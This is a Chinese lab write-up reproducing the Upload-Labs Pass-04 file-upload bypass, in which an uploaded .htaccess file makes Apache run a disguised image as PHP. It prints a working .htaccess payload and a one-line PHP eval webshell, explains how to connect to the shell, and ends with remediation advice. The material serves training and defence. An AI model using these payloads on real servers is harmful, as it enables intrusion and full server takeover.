# Upload-Labs-04 黑名单绕过（.htaccess 注入） 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 文件上传 —— 黑名单遗漏 `.htaccess` 导致配置注入 |
| 风险等级 | 高危（可完全绕过黑名单，执行任意脚本） |
| 影响范围 | Apache 环境且上传目录允许 `.htaccess` 覆盖 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **攻击机**：本机（Burp Suite、蚁剑）
- **辅助工具**：记事本（保存 `.htaccess` 文件）

## 3. 漏洞原理分析

Pass-04 的后端黑名单 `$deny_ext` 包含了几乎所有可执行脚本后缀（`.php`、`.php3`、`.phtml`、`.pht` 等），但未包含 `.htaccess`。

`.htaccess` 是 Apache 的分布式配置文件，可覆盖目录级别的配置。攻击者上传包含 `SetHandler` 或 `AddType` 指令的 `.htaccess` 后，可使服务器将任意后缀文件（如 `.jpg`）当作 PHP 解析，从而绕过黑名单限制。

## 4. 复现步骤

### 4.1 构造恶意文件

**文件 1：`.htaccess`**

新建文本文件，写入：

```apache
SetHandler application/x-httpd-php
```

**文件 2：图片马 `shell.jpg`**

内容为：

```php
<?php @eval($_POST['x']);?>
```

### 4.2 上传配置文件

在 Pass-04 页面先上传 `.htaccess` 文件，提示“上传成功”。

### 4.3 上传图片马

再上传 `shell.jpg`，同样提示成功。

### 4.4 验证 Webshell 连通性

- 访问 `http://upload-labs:83/upload/shell.jpg`，页面空白（说明 Apache 已将其视为 php 执行）
- 蚁剑连接 URL `http://upload-labs:83/upload/shell.jpg`，密码 `x`，连接成功

## 5. 风险分析

- 攻击者获得 Webshell 后，可执行任意 PHP 代码，控制服务器
- 若服务器存在 SUID 提权漏洞，可从 `www-data` 提升至 `root` 权限
- 可篡改网站内容、植入挖矿程序、发起横向移动等

## 6. 修复建议

- 黑名单加入 `.htaccess` 和 `.user.ini`
- 禁用上传目录的 `AllowOverride`：在 Apache 配置中将上传目录的 `AllowOverride` 设为 `None`
- 随机重命名文件：使攻击者无法预测文件名，也无法利用 `.htaccess` 影响其他文件
- 分离上传目录与执行目录：上传目录不配置 PHP 执行权限（如通过 `RemoveHandler` 移除 `.php` 解析）
- 定期审查 Apache 配置：确保 `AllowOverride` 仅在必要目录开放

## 7. 参考资料

- Upload-Labs 源码（`Pass-04/index.php`）
- Apache 官方文档：`.htaccess` 指南
- GTFOBins：SUID 提权利用
- OWASP File Upload Prevention Cheat Sheet
